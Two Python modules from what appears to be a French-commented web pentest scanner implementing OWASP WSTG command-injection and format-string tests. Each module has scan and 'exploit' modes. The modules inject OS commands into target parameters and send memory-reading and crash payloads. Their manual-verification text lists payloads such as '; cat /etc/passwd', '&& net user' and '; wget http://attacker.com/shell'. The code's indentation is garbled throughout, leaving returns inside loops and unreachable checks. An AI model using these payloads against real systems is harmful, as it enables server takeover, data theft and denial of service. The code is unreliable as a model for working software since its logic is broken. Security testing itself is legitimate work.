# modules/inpv/inpv_12.py
"""
WSTG-INPV-12: Testing for Command Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import time
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_12(BaseModule):
    """
    Module de test pour les injections de commandes système
    Détecte l'exécution de commandes arbitraires
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Command Injection"
        self.wstg_id = "WSTG-INPV-12"
        self.description = "Test for OS command injection vulnerabilities"

        # Payloads
        self.payloads = load_payloads('command_injection.txt')

        # Séparateurs de commandes
        self.command_separators = [';', '|', '||', '&', '&&', '`', '$()']

        # Commandes de test (inoffensives)
        self.test_commands = {
        'unix': {
        'id': 'id',
        'whoami': 'whoami',
        'pwd': 'pwd',
        'ls': 'ls -la',
        'sleep': 'sleep 5',
        'echo': 'echo WOMA_TEST',
        'uname': 'uname -a'
        },
        'windows': {
        'id': 'whoami',
        'whoami': 'whoami',
        'pwd': 'cd',
        'ls': 'dir',
        'sleep': 'ping -n 6 127.0.0.1',
        'echo': 'echo WOMA_TEST',
        'uname': 'ver'
        }
        }

        # Signatures de succès
        self.success_signatures = [
        'uid=', 'gid=', 'groups=',
        'root:', 'bin:', 'daemon:',
        'WOMA_TEST',
        'Microsoft Windows',
        'Linux version',
        'Darwin Kernel',
        'drwxr', '-rw-r--',
        'total ', 'Directory of'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections de commandes
        """
        self.logger.info(f" Scan Command Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester avec des séparateurs
            for point in entry_points:
                await self._test_command_injection(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Exécution de commandes système
        """
        self.logger.info(f" Exploitation Command Injection sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Déterminer l'OS
            os_type = await self._detect_os(vuln)

            # Exécuter des commandes
            cmd_results = await self._execute_commands(vuln, os_type)

            if cmd_results:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.5
                vuln.os_type = os_type
                vuln.command_results = cmd_results
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée (paramètres qui semblent exécuter des commandes)
        """
        entry_points = []

        # Mots-clés indicateurs de commandes
        cmd_keywords = [
        'ping', 'traceroute', 'nslookup', 'dig', 'host',
        'cmd', 'exec', 'system', 'shell', 'command',
        'hostname', 'whois', 'finger', 'nmap', 'netstat',
        'ipconfig', 'ifconfig', 'route', 'arp', 'tracert',
        'path', 'dir', 'ls', 'cat', 'type', 'more'
        ]

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    # Vérifier le nom du paramètre
                    if any(keyword in name.lower() for keyword in cmd_keywords):
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })
                        # Vérifier la valeur (souvent une IP ou hostname)
                    elif self._looks_like_command_target(value):
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })

                        # Crawler pour trouver d'autres paramètres
                        try:
                            response, status, headers = await self.http.get(self.target)
                            forms = self._extract_forms(response)

                            for form in forms:
                                for field in form['fields']:
                                    field_name = field['name'].lower()
                                    if any(keyword in field_name for keyword in cmd_keywords):
                                        entry_points.append({
                                        'url': form['action'],
                                        'method': form['method'],
                                        'parameter': field['name'],
                                        'type': 'form',
                                        'form_data': form
                                        })

                        except Exception as e:
                            self.logger.debug(f"Erreur crawling: {e}")

                            return entry_points

        return entry_points
    def _looks_like_command_target(self, value: str) -> bool:
        """
        Vérifie si une valeur ressemble à une cible de commande
        """
        # IP address
        ip_pattern = r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$'
        if re.match(ip_pattern, value):
            return True

            # Domain name
            domain_pattern = r'^[a-zA-Z0-9][a-zA-Z0-9\-\.]+\.[a-zA-Z]{2,}$'
            if re.match(domain_pattern, value):
                return True

                # Hostname simple
                if value.isalnum() and len(value) > 2:
                    return True

                    return False

    async def _test_command_injection(self, point: Dict):
        """
        Teste un point d'entrée pour l'injection de commandes
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')
        original = point.get('original_value', '127.0.0.1')

        # Tester différents séparateurs
        for separator in self.command_separators:
            # Test avec echo (inoffensif)
            payload = f"{original}{separator}echo WOMA_TEST"

            try:
                encoded_payload = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded_payload}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    data = {param: payload}
                    response, status, headers = await self.http.post(url, data=data)

                    if 'WOMA_TEST' in response:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="Command Injection",
                        description=f"Parameter '{param}' allows command injection",
                        severity=Severity.CRITICAL,
                        cvss=9.0,
                        url=url,
                        parameter=param,
                        method=method,
                        separator=separator,
                        evidence=f"Command executed with separator '{separator}'",
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-community/attacks/Command_Injection",
                        "https://portswigger.net/web-security/os-command-injection"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

            except Exception as e:
                continue

    async def _detect_os(self, vuln: Vulnerability) -> str:
        """
        Détecte l'OS du serveur
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Tester des commandes Unix
        for cmd_name, cmd in self.test_commands['unix'].items():
            try:
                payload = f"; {cmd}"
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    for sig in self.success_signatures:
                        if sig in response:
                            return 'unix'

            except:
                continue

                # Tester des commandes Windows
                for cmd_name, cmd in self.test_commands['windows'].items():
                    try:
                        payload = f"& {cmd}"
                        encoded = urllib.parse.quote(payload)

                        if method.upper() == 'GET':
                            test_url = f"{url}?{param}={encoded}"
                            response, status, headers = await self.http.get(test_url)
                        else:
                            response, status, headers = await self.http.post(url, data={param: payload})

                            for sig in self.success_signatures:
                                if sig in response:
                                    return 'windows'

                    except:
                        continue

                    return 'unknown'

    async def _execute_commands(self, vuln: Vulnerability, os_type: str) -> Dict:
        """
        Exécute des commandes système
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        results = {}

        commands = self.test_commands.get(os_type, self.test_commands['unix'])

        for cmd_name, cmd in commands.items():
            try:
                # Choisir un séparateur approprié
                separator = ';' if os_type == 'unix' else '&'
                payload = f"{separator} {cmd}"
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Extraire la sortie
                    output = self._extract_command_output(response)
                    if output:
                        results[cmd_name] = output

            except Exception as e:
                continue

            return results

    def _extract_command_output(self, response: str) -> Optional[str]:
        """
        Extrait la sortie de la commande de la réponse
        """
        # Chercher des patterns de sortie
        lines = response.split('\n')
        output_lines = []

        for line in lines:
            line = line.strip()
            if line and len(line) < 200: # Ignorer les lignes trop longues
                for sig in self.success_signatures:
                    if sig in line:
                        output_lines.append(line)
                        break

                        if output_lines:
                            return '\n'.join(output_lines[:5])

                            return None

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle Command Injection sur {vuln.parameter}",
        'steps': [
        f"1. Test basique: {vuln.url}?{vuln.parameter}=127.0.0.1; id",
        "2. Si 'uid=' apparaît, injection confirmée",
        "3. Pour Windows: & whoami",
        "4. Test avec séparateurs: ; | || & && ` $()",
        "5. Commande inoffensive: ; echo WOMA_TEST",
        "6. Time-based: ; sleep 5 (observer le délai)"
        ],
        'command_examples': """
        # Unix/Linux
        ; id
        | id
        || id
        && id
        `id`
        $(id)
        ; cat /etc/passwd
        ; uname -a
        ; wget http://attacker.com/shell

        # Windows
        & whoami
        | dir
        || ipconfig
        && net user
        `powershell -c whoami`
        & ping -n 6 127.0.0.1

        # Encodage URL
        %3B%20id
        %7C%20whoami
        %26%26%20dir
        """,
        'risk': "Exécution de commandes système, RCE, compromission totale",
        'impact': "Prise de contrôle du serveur, exfiltration de données, pivot"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections de commandes:

        1. Éviter les appels système:
        - Utiliser des API natives plutôt que des commandes shell
        - Ex: utiliser des bibliothèques ping, DNS, etc.

        2. Validation stricte:
        - Liste blanche des valeurs autorisées
        - Types stricts (IP, hostname, entier)
        - Rejeter les caractères spéciaux: ; | & ` $ ( ) { }

        3. Échappement:
        - escapeshellarg(), escapeshellcmd() (PHP)
        - shlex.quote() (Python)
        - Utiliser des tableaux de paramètres (pas de concaténation)

        4. Principe du moindre privilège:
        - L'application doit tourner avec un utilisateur non privilégié
        - Chroot ou conteneurisation

        5. WAF/Règles:
        - Bloquer les patterns d'injection
        - Détecter les séparateurs de commandes
        """# modules/inpv/inpv_13.py
"""
        WSTG-INPV-13: Testing for Format String Injection
        OWASP Web Security Testing Guide v4.2
        Version: Production 1.0
        """

import re
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_13(BaseModule):
    """
    Module de test pour les injections de format string
    Détecte les vulnérabilités dans les fonctions printf/sprintf
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Format String Injection"
        self.wstg_id = "WSTG-INPV-13"
        self.description = "Test for format string injection vulnerabilities"

        # Payloads
        self.payloads = load_payloads('format_string.txt')

        # Spécificateurs de format
        self.format_specifiers = [
        '%s', '%x', '%d', '%c', '%p', '%n', '%hn',
        '%hhn', '%.20d', '%08x', '%*.*d', '%1$s', '%2$x'
        ]

        # Signatures de vulnérabilité
        self.vuln_signatures = [
        '41414141', # AAAA en hex
        '0x41414141',
        'Segmentation fault',
        'Access violation',
        'stack smashing',
        'buffer overflow',
        'illegal instruction',
        'memory dump',
        'stack trace',
        'core dumped'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections format string
        """
        self.logger.info(f" Scan Format String Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester avec des format strings
            for point in entry_points:
                await self._test_format_string(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Lecture mémoire et crash
        """
        self.logger.info(f" Exploitation Format String sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter de lire la mémoire
            memory_data = await self._read_memory(vuln)

            # Tenter de causer un crash
            crashed = await self._attempt_crash(vuln)

            if memory_data or crashed:
                vuln.confirmed = True
                vuln.severity = Severity.HIGH
                vuln.cvss = 8.0
                vuln.memory_data = memory_data
                vuln.crashed = crashed
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    entry_points.append({
                    'url': base,
                    'method': 'GET',
                    'parameter': name,
                    'original_value': value,
                    'type': 'url'
                    })

                    # Crawler pour trouver d'autres paramètres
                    try:
                        response, status, headers = await self.http.get(self.target)
                        forms = self._extract_forms(response)

                        for form in forms:
                            for field in form['fields']:
                                entry_points.append({
                                'url': form['action'],
                                'method': form['method'],
                                'parameter': field['name'],
                                'type': 'form',
                                'form_data': form
                                })

                    except Exception as e:
                        self.logger.debug(f"Erreur crawling: {e}")

                        return entry_points

    async def _test_format_string(self, point: Dict):
        """
        Teste un point avec des format strings
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        # Payload avec AAAA pour identifier les réflexions
        test_payload = "AAAA" + "%x" * 20 # 20 spécificateurs

        try:
            encoded = urllib.parse.quote(test_payload)

            if method.upper() == 'GET':
                test_url = f"{url}?{param}={encoded}"
                response, status, headers = await self.http.get(test_url)
            else:
                data = {param: test_payload}
                response, status, headers = await self.http.post(url, data=data)

                # Vérifier les signes de vulnérabilité
                if self._is_vulnerable(response):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="Format String Injection",
                    description=f"Parameter '{param}' is vulnerable to format string injection",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    parameter=param,
                    method=method,
                    evidence=self._extract_evidence(response),
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/Format_string_attack",
                    "https://portswigger.net/web-security/format-string"
                    ]
                    )
                    self.vulnerabilities.append(vuln)

        except Exception as e:
            self.logger.debug(f"Erreur test format string: {e}")

    def _is_vulnerable(self, response: str) -> bool:
        """
        Vérifie si la réponse indique une vulnérabilité
        """
        # Chercher des adresses mémoire (0x...)
        hex_pattern = r'0x[0-9a-fA-F]{8}'
        if re.search(hex_pattern, response):
            return True

            # Chercher des séquences de AAAA (41414141)
            for sig in self.vuln_signatures:
                if sig in response:
                    return True

                    # Chercher des piles d'appels
                    stack_patterns = [
                    'at ', ' in ', 'line ', 'Stack trace',
                    'Exception in thread', 'error', 'warning'
                    ]

                    stack_count = 0
                    for pattern in stack_patterns:
                        if pattern in response.lower():
                            stack_count += 1

                            return stack_count >= 2

    async def _read_memory(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente de lire la mémoire avec des format strings
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Différents payloads pour lire la mémoire
        payloads = [
        "%x %x %x %x %x %x %x %x %x %x",
        "%p %p %p %p %p %p %p %p %p %p",
        "%d %d %d %d %d %d %d %d %d %d",
        "%s %s %s %s %s %s %s %s %s %s"
        ]

        results = []

        for payload in payloads:
            try:
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Extraire les valeurs hexadécimales
                    hex_values = re.findall(r'(?:0x)?[0-9a-fA-F]{8}', response)
                    if hex_values:
                        results.extend(hex_values[:10])

            except Exception as e:
                continue

            return ', '.join(results) if results else None

    async def _attempt_crash(self, vuln: Vulnerability) -> bool:
        """
        Tente de crasher l'application
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Payloads qui peuvent causer un crash
        crash_payloads = [
        "%n%n%n%n%n%n%n%n%n%n",
        "%s%s%s%s%s%s%s%s%s%s",
        "%.5000x" * 10,
        "%*.*d" * 20
        ]

        for payload in crash_payloads:
            try:
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Si le status est 500 ou si la réponse est vide
                    if status >= 500 or len(response) < 100:
                        return True

            except Exception as e:
                # Exception = probablement crash
                return True

                return False

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _extract_evidence(self, response: str) -> str:
        """
        Extrait une preuve de la vulnérabilité
        """
        # Chercher des adresses mémoire
        hex_match = re.search(r'(0x[0-9a-fA-F]{8})', response)
        if hex_match:
            return f"Memory address leaked: {hex_match.group(1)}"

            # Chercher des erreurs
            for sig in self.vuln_signatures:
                if sig in response:
                    return f"Error signature: {sig}"

                    return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle Format String sur {vuln.parameter}",
        'steps': [
        f"1. Testez: {vuln.url}?{vuln.parameter}=AAAA%x.%x.%x.%x",
        "2. Si '41414141' ou des adresses hex apparaissent, vulnérable",
        "3. Essayez: %p.%p.%p.%p pour des adresses mémoire",
        "4. Testez: %s.%s.%s pour tenter de crasher",
        "5. Observez les erreurs 500 ou les stack traces"
        ],
        'payloads': """
        # Lecture de la pile
        %x.%x.%x.%x.%x.%x
        %p.%p.%p.%p.%p.%p
        %d.%d.%d.%d.%d.%d

        # Accès paramétré
        %1$p %2$p %3$p %4$p
        %1$x %2$x %3$x %4$x

        # Écriture mémoire (dangereux)
        %n (peut causer un crash)
        %.5000x%n (débordement)

        # Pour identifier le type
        AAAA%p BBBB%p CCCC%p
        """,
        'risk': "Lecture mémoire, crash applicatif, exécution de code",
        'impact': "Fuites d'informations sensibles, déni de service"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections format string:

        1. Ne jamais utiliser d'entrées utilisateur directement dans des fonctions de format:
        - printf(user_input) → Dangereux
        - printf("%s", user_input) → Sûr

        2. Utiliser des fonctions avec format fixe:
        - puts() au lieu de printf()
        - write() au lieu de fprintf()
        - String concatenation plutôt que format

        3. Langages modernes:
        - Python: utiliser format() avec paramètres nommés
        - Java: utiliser MessageFormat avec validation
        - C#: utiliser StringBuilder ou interpolation

        4. Validation:
        - Limiter la longueur des entrées
        - Rejeter les caractères '%'
        - Échapper les '%' en '%%'

        5. Compilation sécurisée:
        - Activer les protections du compilateur
        - FORTIFY_SOURCE (gcc)
        - Canaries de pile
        """
